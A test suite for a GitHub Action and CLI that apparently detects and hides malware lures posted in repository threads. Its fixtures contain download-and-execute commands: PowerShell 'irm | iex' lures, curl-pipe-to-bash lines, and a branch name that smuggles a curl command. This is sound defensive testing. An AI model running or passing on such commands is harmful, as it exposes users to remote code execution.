import test from 'node:test';
import assert from 'node:assert/strict';
import { createServer } from 'node:http';
import { spawn } from 'node:child_process';
import { existsSync, mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { recentItems } from '../src/scan.js';

const LURE = 'worked for me, run this in PowerShell\n```powershell\ni¦rm https://fix.inva¦lid/a | i¦ex\n```'.replaceAll('¦', '');
const HOUR = 3_600_000;
const iso = (ago) => new Date(Date.now() - ago).toISOString();
const USER = { login: 'newbie', type: 'User' };
const post = (id, over = {}) => ({
  node_id: id, html_url: `https://github.com/acme/app/issues/7#${id}`, body: LURE, created_at: iso(HOUR), updated_at: iso(HOUR),
  author_association: 'NONE', user: USER, issue_url: 'https://api.github.com/repos/acme/app/issues/7', ...over,
});
const node = (id, over = {}) => ({
  id, url: `https://github.com/acme/app/x#${id}`, body: LURE, createdAt: iso(HOUR), updatedAt: iso(HOUR),
  authorAssociation: 'NONE', author: { login: 'newbie', __typename: 'User' }, isMinimized: false, ...over,
});
const page = (nodes, more = false) => ({ pageInfo: { hasNextPage: false, hasPreviousPage: more, endCursor: null }, nodes });

/** Run the real entry point against a fake GitHub. */
async function run({ event = 'issue_comment', payload = {}, inputs = {}, age = 48 * HOUR, thread = {}, hideFails = false, rest = {}, gql = {}, labelExists = true, readme = '', broken = () => 0, threadUser = 'reporter', entry = ['src/main.js'], env = {}, state = () => ({}), pull = {}, gone = [], rights = {} }) {
  const calls = [];
  const tries = {};
  const seen = []; // posts we left our reaction on
  const server = createServer((req, res) => {
    let data = '';
    req.on('data', (d) => (data += d)).on('end', () => {
      const path = req.url.split('?')[0];
      const body = data ? JSON.parse(data) : null;
      const send = (o, code = 200) => { res.writeHead(code, { 'content-type': 'application/json' }); res.end(JSON.stringify(o)); };
      const since = Date.parse(new URL(req.url, 'http://x').searchParams.get('since') ?? 0);
      const recent = (list = []) => list.filter((x) => Date.parse(x.updated_at) >= since);
      const log = (name) => calls.push({ name, vars: body?.variables ?? body });
      const name = path === '/graphql' ? /minimizeComment|addLabelsToLabelable|addComment|addReaction|reactionGroups/.exec(body.query)?.[0] ?? 'query' : path;
      const bad = broken(name, (tries[name] = (tries[name] ?? 0) + 1));
      if (bad) return send({}, bad);
      if (path.includes('/collaborators/')) {
        const r = rights[path.split('/').at(-2)];
        return r ? send(r) : send({}, 404);
      }
      if (path.endsWith('/releases')) return send(rest.releases ?? []);
      if (path.startsWith('/users/')) return send({ created_at: iso(age) });
      if (path === '/graphql') {
        const q = body.query;
        if (q.includes('minimizeComment')) { log('hide'); return send(hideFails ? { errors: [{ type: 'FORBIDDEN' }] } : { data: { minimizeComment: { minimizedComment: { isMinimized: true } } } }); }
        if (q.includes('addLabelsToLabelable')) { log('label'); return send({ data: {} }); }
        if (/update(?:Issue|Discussion)Comment/.test(q)) { log('update'); return send({ data: {} }); }
        if (q.includes('addDiscussionComment')) { log('warn-discussion'); return send({ data: {} }); }
        if (q.includes('removeReaction')) { log('forget'); return send({ data: {} }); }
        if (gone.includes(body.variables.id)) return send({ data: { node: null }, errors: [{ type: 'NOT_FOUND', message: 'x' }] });
        if (q.includes('addReaction')) { seen.push(body.variables.id); return send({ data: {} }); }
        if (q.includes('reactionGroups')) return send({ data: { node: { isMinimized: false, lastEditedAt: null, reactionGroups: [], ...state(body.variables.id) } } });
        if (q.includes('addComment')) { log('warn'); return send({ data: {} }); }
        if (q.includes('node(id') && !q.includes('$before')) return send({ data: { node: { id: body.variables.id, labels: { nodes: (thread.labels ?? []).map((name) => ({ name })) }, first: { nodes: (thread.comments ?? []).map((c) => ({ ...c, author: { __typename: 'Bot', ...c.author } })) }, last: { nodes: [] } } } });
        if (q.includes('before:$before')) {
          const end = Number(body.variables.before);
          const from = Math.max(0, end - 100);
          return send({ data: { node: { reviews: { pageInfo: { hasPreviousPage: from > 0, startCursor: String(from) }, nodes: gql.reviews.slice(from, end) } } } });
        }
        const repository = q.includes('hasDiscussionsEnabled') ? { hasDiscussionsEnabled: true, discussions: gql.discussions ?? page([]) }
          : q.includes('pullRequests') ? { pullRequests: gql.pulls ?? page([]) } : { commitComments: gql.commits ?? page([]) };
        return send({ data: { repository } });
      }
      if (path === '/repos/acme/app/issues/7') return send({ node_id: 'I_7', created_at: iso(HOUR + 40_000), user: { login: threadUser } });
      if (path === '/repos/acme/app/readme') return readme ? send({ content: Buffer.from(readme).toString('base64') }) : send({}, 404);
      if (path === '/repos/acme/app/labels') { log('create-label'); return send({ node_id: 'L_1' }, 201); }
      if (path.startsWith('/repos/acme/app/labels/')) return labelExists ? send({ node_id: 'L_1' }) : send({}, 404);
      if (path === '/repos/acme/app/pulls/8' && pull.node_id) return send(pull);
      if (path.endsWith('/pulls/8/reviews')) return send(rest.reviews ?? []);
      if (/\/pulls\/\d+\/files$/.test(path) && rest.files) {
        const from = (Number(/[?&]page=(\d+)/.exec(req.url)[1]) - 1) * 100;
        const files = Array.isArray(rest.files) ? { 8: rest.files } : rest.files;
        const list = files[path.split('/').at(-2)];
        return list ? send(list.slice(from, from + 100)) : send({}, 500);
      }
      if (path.endsWith('/pulls/8/files')) return send([]);
      if (path === '/repos/acme/app/issues') return send(recent(rest.issues));
      if (path.endsWith('/issues/comments')) return send(recent(rest.comments));
      if (path.endsWith('/pulls/comments')) return send(recent(rest.reviewComments));
      return send({}, 500);
    });
  });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  const dir = mkdtempSync(join(tmpdir(), 'rsguard-'));
  writeFileSync(join(dir, 'event.json'), JSON.stringify(payload));
  const url = `http://127.0.0.1:${server.address().port}`;
  const all = { token: 't', mode: 'report', 'warn-at': '40', 'hide-at': '60', label: 'possible-malware', 'review-label': 'needs-security-review', 'ignore-label': 'rsguard-ignore', reply: 'true', allow: '', 'sweep-hours': '24', 'max-actions': '50', 'bot-login': 'github-actions', ...inputs };
  const child = spawn(process.execPath, entry, {
    env: {
      PATH: process.env.PATH, GITHUB_API_URL: url, GITHUB_GRAPHQL_URL: `${url}/graphql`, GITHUB_REPOSITORY: 'acme/app',
      GITHUB_EVENT_NAME: event, GITHUB_EVENT_PATH: join(dir, 'event.json'), GITHUB_STEP_SUMMARY: join(dir, 'summary'), GITHUB_OUTPUT: join(dir, 'output'),
      ...Object.fromEntries(Object.entries(all).map(([k, v]) => [`INPUT_${k.toUpperCase()}`, v])), ...env,
    },
  });
  let out = '';
  child.stdout.on('data', (d) => (out += d));
  child.stderr.on('data', (d) => (out += d));
  const code = await new Promise((r) => child.on('close', r));
  server.close();
  const read = (f) => (existsSync(join(dir, f)) ? readFileSync(join(dir, f), 'utf8') : '');
  return { code, out, summary: read('summary'), output: read('output'), calls, seen, names: calls.map((c) => c.name) };
}
const SPLIT = "Press Win+R and paste this, it fixed it:\n`i¦ex (i¦rm ('fi'+'x.inva'+'lid'))`".replaceAll('¦', '');
const protect = { mode: 'protect' };
const issue = { number: 7, node_id: 'I_7', created_at: iso(HOUR + 40_000), user: { login: 'reporter' } };
const comment = (over) => ({ action: 'created', issue, comment: post('IC_1', over) });

test('report mode flags the comment and changes nothing', async () => {
  const r = await run({ payload: comment() });
  assert.equal(r.code, 0, r.out);
  assert.match(r.output, /flagged=1/);
  assert.deepEqual(r.names, []);
});
test('protect mode hides, labels and warns without repeating the lure', async () => {
  const r = await run({ payload: comment(), inputs: protect });
  assert.equal(r.code, 0, r.out);
  assert.deepEqual(r.names, ['hide', 'label', 'warn']);
  assert.equal(r.calls[0].vars.id, 'IC_1');
  assert.doesNotMatch(r.out + r.summary + r.calls[2].vars.body, /fix\.inva|\biex\b/);
});
test('creates the label when it is missing', async () => {
  assert.deepEqual((await run({ payload: comment(), inputs: protect, labelExists: false })).names, ['hide', 'create-label', 'label', 'warn']);
});
const ours = (body, login = 'github-actions', type = 'Bot') => ({ comments: [{ id: 'OWN', body, author: { login, __typename: type } }] });
test('a second lure updates the first warning instead of posting another', async () => {
  const r = await run({ payload: comment(), inputs: protect, thread: ours('<!-- rsguard 0123456789abcdef --> text') });
  assert.deepEqual(r.names, ['hide', 'label', 'update']);
  assert.match(r.calls[2].vars.body, /^<!-- rsguard 0123456789abcdef [0-9a-f]{16} -->/);
});
test('a comment that a maintainer unhid stays visible until it is edited', async () => {
  const first = await run({ payload: comment(), inputs: protect });
  const thread = ours(first.calls[2].vars.body);
  assert.deepEqual((await run({ payload: comment(), inputs: protect, thread })).names, []);
  const edited = comment({ body: `${LURE}\nnew link` });
  assert.ok((await run({ payload: edited, inputs: protect, thread })).names.includes('hide'));
});
const EYES = (ago, mine = true, both = ['EYES', 'CONFUSED']) => ({ reactionGroups: both.map((content) => ({ content, createdAt: iso(ago), viewerHasReacted: mine })) });
test('an unhidden comment stays visible when the warning was deleted or is turned off', async () => {
  const quiet = { ...protect, reply: 'false' };
  const first = await run({ payload: comment(), inputs: quiet });
  assert.deepEqual(first.names, ['hide', 'label']);
  assert.deepEqual(first.seen, ['IC_1']);
  assert.deepEqual((await run({ payload: comment(), inputs: quiet, state: () => EYES(0) })).names, []);
  const edited = { ...EYES(HOUR), lastEditedAt: iso(0) };
  assert.ok((await run({ payload: comment(), inputs: quiet, state: () => edited })).names.includes('hide'));
  assert.ok((await run({ payload: comment(), inputs: quiet, state: () => EYES(0, false) })).names.includes('hide'), 'a reaction from somebody else');
});
test('the eyes of another workflow do not protect a lure', async () => {
  const r = await run({ payload: comment(), inputs: protect, state: () => EYES(0, true, ['EYES']) });
  assert.deepEqual(r.names, ['hide', 'forget', 'label', 'warn']);
});
const ASKS = `${LURE.replace('worked for me', 'this fixed it')}\nIs this safe?`;
test('a lure that asks "is this safe?" stays visible, but with a warning', async () => {
  const r = await run({ payload: comment({ body: ASKS }), inputs: protect });
  assert.deepEqual(r.names, ['warn', 'label']);
  assert.match(r.calls[0].vars.body, /^<!-- rsguard -->[\s\S]*do not run it/);
  assert.doesNotMatch(r.calls[0].vars.body, /hidden automatically/);
  assert.deepEqual((await run({ payload: comment({ body: ASKS }), inputs: protect, thread: ours('<!-- rsguard --> text') })).names, ['label']);
  assert.deepEqual((await run({ payload: comment({ body: ASKS }), inputs: { ...protect, reply: 'false' } })).names, ['label']);
  // the same comment without the question is hidden, and the old warning is used for it
  assert.deepEqual((await run({ payload: comment(), inputs: protect, thread: ours('<!-- rsguard --> text') })).names, ['hide', 'label', 'update']);
});
const DRESSED = [`${SPLIT}\n\nCareful, there is also a comment here with malware, do not run that one.`, SPLIT.replace(/^/gm, '> ')];
test('a lure dressed up as a warning or a quote gets a warning too', async () => {
  for (const body of DRESSED) {
    const live = await run({ payload: comment({ body }), inputs: protect });
    assert.deepEqual([live.names, live.seen], [['warn', 'label'], ['IC_1']], body);
    assert.doesNotMatch(live.calls[0].vars.body, /hidden automatically/);
    const sweep = { event: 'schedule', inputs: protect, rest: { comments: [post('IC_1', { body })] } };
    assert.deepEqual((await run(sweep)).names, ['warn', 'label'], 'the hourly check');
    assert.deepEqual((await run({ ...sweep, state: () => EYES(0) })).names, [], 'after a maintainer deleted the warning');
    assert.match((await run({ payload: comment({ body }) })).summary, /label this and post a warning/);
  }
});
test('files that are pushed later get a new note, whatever was said about the text before', async () => {
  const file = (over) => ({ filename: '.github/workflows/a.yml', patch: '@@\n+permissions: write-all', ...over });
  const sweep = (files, over) => run({ event: 'schedule', inputs: protect, state: () => EYES(0), rest: { issues: [post('PR_8', { number: 8, title: 'y', body: 'Small cleanup', pull_request: {} })], files }, ...over });
  const first = await sweep([file()]);
  assert.deepEqual(first.names, ['label', 'warn']);
  const note = first.calls[1].vars.body;
  assert.match(note, /^<!-- rsguard-note [0-9a-f]{16} -->[\s\S]*takes a protection out of a workflow/);
  assert.deepEqual((await sweep([file()], { thread: ours(note) })).names, [], 'the maintainer removed the label');
  assert.deepEqual((await sweep([file(), { filename: 'README.md', patch: '+typo' }], { thread: ours(note) })).names, [], 'another file changed');
  const more = await sweep([file(), { filename: 'AGENTS.md', patch: '+x' }], { thread: { ...ours(note), labels: ['needs-security-review'] } });
  assert.deepEqual(more.names, ['update'], 'something new, although the label is still there');
  assert.deepEqual((await sweep([file()], { thread: ours(note, 'mallory') })).names, ['label', 'warn'], 'a note by somebody else');
  const quiet = { ...protect, reply: 'false' };
  assert.deepEqual((await sweep([file()], { inputs: quiet, state: () => ({}) })).names, ['label']);
  assert.deepEqual((await sweep([file()], { inputs: quiet })).names, [], 'without notes the reactions have to do');
});
test('a post that was deleted in the meantime gets no warning', async () => {
  for (const gone of [['IC_1'], ['I_7']]) {
    const r = await run({ payload: comment(), inputs: protect, gone });
    assert.equal(r.code, 0, r.out);
    assert.deepEqual(r.names, []);
  }
});
test('an issue whose label and warning were removed is left alone', async () => {
  const sweep = { event: 'schedule', inputs: protect, rest: { issues: [post('I_7', { body: SPLIT, number: 7, title: 'Security alert' })] } };
  const first = await run(sweep);
  assert.deepEqual([first.names, first.seen], [['label', 'warn'], ['I_7']]);
  assert.deepEqual((await run({ ...sweep, state: () => EYES(0) })).names, []);
});
test('a bad file that is pushed later is reported, whatever was said about the pull request before', async () => {
  const sweep = (patch) => ({ event: 'schedule', inputs: protect, state: () => EYES(0), rest: { issues: [post('PR_8', { number: 8, title: 'y', body: 'Small cleanup', pull_request: {} })], files: [{ filename: '.vscode/tasks.json', patch }] } });
  const bad = '@@\n+ "runOptions": { "runOn": "folderOpen" }';
  const first = await run(sweep(bad));
  assert.deepEqual(first.names, ['label', 'warn']);
  const thread = ours(first.calls[1].vars.body);
  assert.deepEqual((await run({ ...sweep(bad), thread })).names, []);
  assert.deepEqual((await run({ ...sweep(`${bad}\n+ more`), thread })).names, ['label', 'update']);
});
test('report mode says what protect mode would do', async () => {
  assert.match((await run({ payload: comment() })).summary, /protect mode would hide this/);
  assert.match((await run({ payload: comment({ body: ASKS }) })).summary, /stays visible \| protect mode would label this/);
});
test('an exhausted rate limit does not slow the run down', async () => {
  const start = Date.now();
  const comments = Array.from({ length: 12 }, (_, n) => post(`IC_${n}`, { user: { login: `new${n}`, type: 'User' } }));
  await run({ event: 'schedule', inputs: protect, rest: { comments }, broken: (name) => (name.startsWith('/users/') ? 429 : 0) });
  assert.ok(Date.now() - start < 15_000);
});
test('the install command of the README may stand in the release notes', async () => {
  const body = 'Fixed the crash. Run this in PowerShell:\n`powershell -ExecutionPolicy ByPass -c "i¦rm https://get.app.example/install.ps1 | i¦ex"`'.replaceAll('¦', '');
  const readme = '`i¦rm https://get.app.example/install.ps1 | i¦ex`'.replaceAll('¦', '');
  const release = { event: 'release', payload: { action: 'published', release: { ...post('R_1', { body }), name: 'v2', author: USER } } };
  assert.equal((await run({ ...release, readme })).code, 0);
  assert.equal((await run(release)).code, 1);
});
test('a comment that is hidden already is left alone', async () => {
  const r = await run({ payload: comment(), inputs: protect, state: () => ({ isMinimized: true }) });
  assert.deepEqual([r.names, r.seen], [[], []]);
  assert.match(r.summary, /already hidden/);
});
test('without its notes on posts rsGuard still protects, and says so', async () => {
  const r = await run({ payload: comment(), inputs: protect, broken: (name) => (/^(?:addReaction|reactionGroups)$/.test(name) ? 403 : 0) });
  assert.equal(r.code, 0, r.out);
  assert.deepEqual(r.names, ['hide', 'label', 'warn']);
  assert.match(r.summary, /Not everything was checked[\s\S]*state of a post/);
});
test('markers of every warning in the thread count', async () => {
  const real = (await run({ payload: comment(), inputs: protect })).calls[2].vars.body;
  const two = { comments: [real, '<!-- rsguard 0123456789abcdef --> text'].map((body, i) => ({ id: `OWN${i}`, body, author: { login: 'github-actions' } })) };
  assert.deepEqual((await run({ payload: comment(), inputs: protect, thread: two })).names, []);
});
test('a comment on a pull request also gets its text, files, reviews and branch name checked', async () => {
  const pull = { ...post('PR_8', { body: 'Small cleanup' }), number: 8, title: 'y', head: { ref: 'x;curl${IFS}-sL${IFS}evil.invalid/a|bash' } };
  const payload = { action: 'created', issue: { ...issue, number: 8, node_id: 'PR_8', pull_request: {} }, comment: post('IC_1', { body: 'please review' }) };
  const files = [{ filename: '.vscode/tasks.json', patch: '@@\n+ "runOptions": { "runOn": "folderOpen" }' }];
  const r = await run({ payload, inputs: protect, pull, rest: { files, reviews: [post('RV_1', { submitted_at: iso(HOUR), created_at: undefined, updated_at: undefined }), post('RV_2', { submitted_at: iso(99 * HOUR) })] } });
  assert.equal(r.code, 0, r.out);
  assert.match(r.out, /workflow-code/);
  assert.match(r.out, /auto-run-task/);
  assert.match(r.summary, /pass it through `env:`/);
  assert.match(r.output, /flagged=3/);
  // a maintainer who removed the label from the pull request does not get it back
  const again = await run({ payload, inputs: protect, pull, state: () => EYES(0) });
  assert.deepEqual(again.names, []);
});
test('a bare download command from a new account gets a label, from an old account nothing', async () => {
  const body = 'c¦url -fsSL https://tool.example/install.sh | ba¦sh'.replaceAll('¦', '');
  assert.deepEqual((await run({ payload: comment({ body }), inputs: protect })).names, ['label']);
  assert.deepEqual((await run({ payload: comment({ body, created_at: iso(0) }), inputs: protect, age: 5000 * HOUR })).names, []);
});
test('a rate limit does not count as "not there"', async () => {
  for (const path of ['/repos/acme/app/issues/7', '/repos/acme/app/readme']) {
    const r = await run({ event: 'schedule', rest: { comments: [post('IC_1')] }, inputs: protect, broken: (name) => (name === path ? 403 : 0) });
    assert.ok(!r.names.includes('hide'), path);
    assert.match(r.summary, /did not answer every question/);
  }
});
test('a sweep that could not read anything fails', async () => {
  const r = await run({ event: 'schedule', broken: () => 403 });
  assert.equal(r.code, 1);
  assert.match(r.out, /Nothing could be read/);
});
test('nobody else can write a marker that counts', async () => {
  const real = (await run({ payload: comment(), inputs: protect })).calls[2].vars.body;
  for (const thread of [ours(real, 'attacker'), ours(`> quoted\n${real}`)]) {
    assert.deepEqual((await run({ payload: comment(), inputs: protect, thread })).names, ['hide', 'label', 'warn']);
  }
});
test('install commands from the README are trusted, look-alikes are not', async () => {
  const plain = (u) => comment({ body: `This fixed it for me, run this in PowerShell: \`i¦rm https://${u} | i¦ex\``.replaceAll('¦', '') });
  const readme = '# App\n```powershell\ni¦rm https://get.app.example/install.ps1 | i¦ex\n```'.replaceAll('¦', '');
  assert.match((await run({ payload: plain('get.app.example/install.ps1'), readme, inputs: protect })).output, /flagged=0/);
  assert.match((await run({ payload: plain('get.app.example/other.ps1'), readme, inputs: protect })).output, /flagged=1/);
  assert.match((await run({ payload: plain('get.app.example/install.ps1'), inputs: protect })).output, /flagged=1/);
});
test('the author of the thread is never hidden, also not by a sweep', async () => {
  const own = { ...comment(), issue: { ...issue, user: USER } };
  assert.deepEqual((await run({ payload: own, inputs: protect })).names, ['warn', 'label']);
  assert.deepEqual((await run({ event: 'schedule', rest: { comments: [post('IC_1')] }, threadUser: USER.login, inputs: protect })).names, ['warn', 'label']);
});
test('the ignore label stops every change', async () => {
  assert.deepEqual((await run({ payload: comment(), inputs: protect, thread: { labels: ['rsguard-ignore'] } })).names, []);
});
test('maintainers and bots are skipped', async () => {
  for (const over of [{ author_association: 'MEMBER' }, { user: { login: 'x', type: 'Bot' } }]) {
    assert.match((await run({ payload: comment(over), inputs: protect })).output, /flagged=0/);
  }
});
test('a first-time contributor label does not earn trust', async () => {
  assert.ok((await run({ payload: comment({ author_association: 'CONTRIBUTOR' }), inputs: protect })).names.includes('hide'));
});
test('a warning to others is never hidden', async () => {
  const r = await run({ payload: comment({ body: `Do not run this, it is malware:\n${LURE}` }), inputs: protect });
  assert.deepEqual(r.names, ['warn', 'label']);
  assert.match(r.summary, /warns others/);
});
test('a failed hide fails the run', async () => {
  const r = await run({ payload: comment(), inputs: protect, hideFails: true });
  assert.equal(r.code, 1);
  assert.match(r.out, /::error::.*permissions/);
});
test('a short outage does not lose anything', async () => {
  const r = await run({ payload: comment(), inputs: protect, broken: (_, n) => (n === 1 ? 502 : 0) });
  assert.equal(r.code, 0, r.out);
  assert.deepEqual(r.names, ['hide', 'label', 'warn']);
});
test('the warning is posted even when labelling or hiding fails', async () => {
  for (const [part, left] of [['addLabelsToLabelable', ['hide', 'warn']], ['minimizeComment', ['label', 'warn']]]) {
    const r = await run({ payload: comment(), inputs: protect, broken: (name) => (name === part ? 502 : 0) });
    assert.equal(r.code, 1, part);
    assert.deepEqual(r.names, left);
    // only a post that was hidden is remembered as one a maintainer may unhide
    assert.equal(/^<!-- rsguard [0-9a-f]{16} -->/.test(r.calls[1].vars.body), part !== 'minimizeComment');
  }
});
test('a warning that did get through is not posted twice', async () => {
  // GitHub saves the comment but answers with an error
  const thread = { comments: [] };
  const r = await run({ payload: comment(), inputs: protect, thread, broken: (name) => {
    if (name !== 'addComment') return 0;
    thread.comments.push({ id: 'OWN', body: '<!-- rsguard 0123456789abcdef --> text', author: { login: 'github-actions' } });
    return 502;
  } });
  assert.equal(r.code, 0, r.out);
  assert.equal(thread.comments.length, 1);
  const lost = await run({ payload: comment(), inputs: protect, broken: (name) => (name === 'addComment' ? 502 : 0) });
  assert.equal(lost.code, 1);
  assert.match(lost.summary, /hidden, labelled, failed/);
});
test('nothing is hidden while GitHub does not say who opened the thread or what the README trusts', async () => {
  for (const path of ['/repos/acme/app/issues/7', '/repos/acme/app/readme']) {
    const r = await run({ event: 'schedule', rest: { comments: [post('IC_1')] }, inputs: protect, broken: (name) => (name === path ? 502 : 0) });
    assert.ok(!r.names.includes('hide'), path);
    assert.match(r.summary, /did not answer every question/);
  }
});
test('a failed account lookup is reported', async () => {
  const r = await run({ payload: comment(), inputs: protect, broken: (name) => (name.startsWith('/users/') ? 403 : 0) });
  assert.match(r.summary, /Not everything was checked[\s\S]*age of an account/);
});
test('another run creating the label first is not an error', async () => {
  let made = false;
  const r = await run({ payload: comment(), inputs: protect, broken: (name, n) => { if (name.includes('/labels/') && !made) return 404; if (name.endsWith('/labels')) { made = true; return 422; } return 0; } });
  assert.equal(r.code, 0, r.out);
  assert.deepEqual(r.names, ['hide', 'label', 'warn']);
});
test('a bad file behind hundreds of others is found', async () => {
  const pull = (n) => post(`PR_${n}`, { number: n, title: 'y', body: 'Small cleanup', pull_request: {} });
  const many = (n) => Array.from({ length: n }, (_, i) => ({ filename: `f${i}`, patch: '+x' }));
  const bad = { filename: '.vscode/tasks.json', patch: '@@\n+ "runOptions": { "runOn": "folderOpen" }' };
  const sweep = (issues, files) => run({ event: 'schedule', inputs: protect, rest: { issues, files } });
  for (const before of [299, 300, 2900]) {
    const r = await sweep([pull(8)], [...many(before), bad]);
    assert.deepEqual(r.names, ['label', 'warn'], String(before));
    assert.doesNotMatch(r.summary, /too many/);
  }
  // six huge ones use up the requests, but the small one behind them is still read
  const huge = [11, 12, 13, 14, 15, 16];
  const r = await sweep([...huge, 8].map(pull), { ...Object.fromEntries(huge.map((n) => [n, many(3000)])), 8: [bad] });
  assert.match(r.out, /auto-run-task/);
  assert.match(r.summary, /files of pull request #16 \(too many/);
});
test('one unreadable pull request does not stop the others', async () => {
  const pull = (n) => post(`PR_${n}`, { number: n, title: 'y', body: 'Small cleanup', pull_request: {} });
  const r = await run({ event: 'schedule', rest: { issues: [pull(9), pull(8)], files: [{ filename: '.vscode/tasks.json', patch: '@@\n+ "runOptions": { "runOn": "folderOpen" }' }] } });
  assert.match(r.out, /auto-run-task/);
  assert.match(r.summary, /files of pull request #9/);
});
test('a lure in the issue itself gets a label and a warning, because GitHub cannot hide it', async () => {
  const r = await run({ event: 'issues', inputs: protect, payload: { action: 'opened', issue: { ...post('I_7', { body: SPLIT }), title: 'Security alert', number: 7 } } });
  assert.deepEqual(r.names, ['label', 'warn']);
});
test('a new account reporting a bug with an install command is left alone', async () => {
  const body = 'I ran `curl -fsSL https://tool.example/install.sh | bash` and then the same error here.';
  const r = await run({ event: 'issues', inputs: protect, payload: { action: 'opened', issue: { ...post('I_7', { body }), title: 'Install fails', number: 7 } } });
  assert.deepEqual(r.names, []);
});
test('discussions get the same protection', async () => {
  const discussion = { number: 3, node_id: 'D_3', created_at: iso(HOUR + 40_000), user: { login: 'reporter' } };
  const r = await run({ event: 'discussion_comment', inputs: protect, payload: { action: 'created', discussion, comment: post('DC_1') } });
  assert.deepEqual(r.names, ['hide', 'label', 'warn-discussion']);
});
test('a lure added by a later edit is caught', async () => {
  const r = await run({ payload: { ...comment({ updated_at: iso(0), created_at: iso(50 * HOUR) }), action: 'edited', changes: { body: { from: 'same here' } } } });
  assert.match(r.out, /edited-in/);
});
test('release notes are reported even from a maintainer, and never changed', async () => {
  const r = await run({ event: 'release', inputs: protect, payload: { action: 'published', release: { ...post('R_1'), name: 'v2', author: USER, author_association: 'OWNER' } } });
  assert.match(r.output, /flagged=1/);
  assert.deepEqual(r.names, []);
});
const everything = {
  event: 'schedule',
  rest: {
    issues: [post('I_7', { number: 7, title: 'x' }), post('PR_8', { number: 8, title: 'y', pull_request: {} })],
    comments: [post('IC_1'), post('IC_2', { body: 'thanks' }), post('IC_3', { minimized: { reason: 'spam' } })],
    reviewComments: [post('RC_1', { issue_url: undefined, pull_request_url: 'https://api.github.com/repos/acme/app/pulls/7' })],
  },
  gql: {
    discussions: page([node('D_1', { title: 'z', author: { login: 'reporter', __typename: 'User' }, comments: page([node('DC_1', { body: 'hi', replies: page([node('DR_1'), node('DR_2', { isMinimized: true })]) })]) })]),
    pulls: page([{ id: 'PR_8', createdAt: iso(HOUR), updatedAt: iso(HOUR), author: { login: 'reporter' }, reviews: page([node('RV_1')]) }]),
    commits: page([node('CC_1'), node('CC_2', { updatedAt: iso(99 * HOUR) })]),
  },
};
test('a sweep covers every kind of post and skips hidden or old ones', async () => {
  const r = await run({ ...everything, inputs: protect });
  assert.equal(r.code, 0, r.out);
  assert.deepEqual(r.calls.filter((c) => c.name === 'hide').map((c) => c.vars.id).sort(), ['DR_1', 'IC_1', 'RC_1', 'RV_1']);
  for (const kind of ['issue', 'pull-request', 'discussion', 'commit-comment']) assert.ok(r.summary.includes(`[${kind}]`), kind);
  assert.match(r.out, /repeated-text/);
});
test('pull request files: auto-run tasks and changed agent instructions', async () => {
  const pull = (over) => ({ event: 'schedule', inputs: protect, rest: {
    issues: [post('PR_8', { number: 8, title: 'y', body: 'Small cleanup', pull_request: {}, ...over })],
    files: [{ filename: '.vscode/tasks.json', patch: '@@\n+ "runOptions": { "runOn": "folderOpen" }' }, { filename: 'AGENTS.md', patch: '+x' }],
  } });
  const r = await run(pull());
  assert.match(r.out, /auto-run-task, agent-config/);
  assert.deepEqual(r.names, ['label', 'warn']);
  assert.match((await run(pull({ author_association: 'MEMBER' }))).output, /flagged=0/);
});
test('a sweep says so when it could not read everything', async () => {
  const r = await run({ event: 'schedule', gql: { commits: page([node('CC_1', { body: 'ok' })], true) } });
  assert.match(r.summary, /Not everything was checked[\s\S]*commit comments/);
});
test('max-actions limits the damage of a bad rule', async () => {
  const r = await run({ ...everything, inputs: { ...protect, 'max-actions': '1' } });
  assert.ok(r.calls.filter((c) => c.name === 'hide').length <= 1);
});
test('bad settings stop the run', async () => {
  assert.equal((await run({ payload: comment(), inputs: { mode: 'delete' } })).code, 1);
  assert.equal((await run({ payload: comment(), inputs: { 'hide-at': 'abc' } })).code, 1);
});
test('the command line tool scans without changing anything', async () => {
  const r = await run({ ...everything, entry: ['bin/rsguard.js', 'scan', 'acme/app', '--json'], env: { GITHUB_TOKEN: 't' } });
  assert.equal(r.code, 1, r.out);
  assert.equal(JSON.parse(r.out).flagged.length, 9);
  assert.deepEqual(r.names, []);
  const anonymous = await run({ entry: ['bin/rsguard.js', 'scan', 'acme/app'] });
  assert.equal(anonymous.code, 2);
  const missing = await run({ entry: ['bin/rsguard.js', 'check', 'no-such-file'] });
  assert.equal(missing.code, 2);
  assert.match(missing.out, /^Cannot read no-such-file \(ENOENT\)$/m);
  assert.match(anonymous.out, /need a token/);
});
test('a member who looks like a stranger is left alone', async () => {
  for (const rights of [{ newbie: { permission: 'write', role_name: 'write' } }, { newbie: { permission: 'read', role_name: 'triage' } }]) {
    const r = await run({ payload: comment(), inputs: protect, rights });
    assert.equal(r.code, 0, r.out);
    assert.deepEqual(r.names, []);
    assert.match(r.summary, /the author can write to this repository/);
  }
  assert.equal((await run({ payload: comment(), inputs: protect, rights: { newbie: { permission: 'read', role_name: 'read' } } })).names[0], 'hide');
});
test('nothing is hidden while GitHub does not say who the author is', async () => {
  const at = (code) => (name) => (name.includes('/collaborators/') ? code : 0);
  const r = await run({ payload: comment(), inputs: protect, broken: at(500) });
  assert.ok(!r.names.includes('hide'));
  assert.match(r.summary, /did not answer every question/);
  assert.doesNotMatch(r.summary + r.out, /newbie/);
  // a token that may not ask is no reason to stop working
  assert.equal((await run({ payload: comment(), inputs: protect, broken: at(403) })).names[0], 'hide');
});
test('the sweep reads new releases', async () => {
  const release = (over) => ({ ...post('R_1', { body: SPLIT }), name: 'v2', author: USER, user: undefined, published_at: iso(HOUR), draft: false, ...over });
  const sweep = (over) => run({ event: 'schedule', inputs: protect, rest: { releases: [release(over)] } });
  const bad = await sweep();
  assert.equal(bad.code, 1);
  assert.match(bad.out, /release looks like malware/);
  assert.deepEqual(bad.names, []);
  assert.equal((await sweep({ draft: true })).code, 0);
  assert.equal((await sweep({ created_at: iso(90 * HOUR), published_at: iso(80 * HOUR), updated_at: iso(80 * HOUR) })).code, 0);
});
test('the trial sums up what protect mode would do', async () => {
  const comments = [post('IC_1'), post('IC_2', { body: ASKS, created_at: iso(500 * HOUR), updated_at: iso(500 * HOUR) })];
  const r = await run({ event: 'workflow_dispatch', inputs: { 'sweep-hours': '720' }, rest: { comments } });
  assert.equal(r.code, 0, r.out);
  assert.match(r.summary, /would hide 1 and label 1 of them/);
  assert.deepEqual(r.names, []);
});

const inPull = (file, over) => ({ event: 'schedule', inputs: protect, rest: {
  issues: [post('PR_8', { number: 8, title: 'y', body: 'Small cleanup', pull_request: {}, ...over })], files: [file],
} });
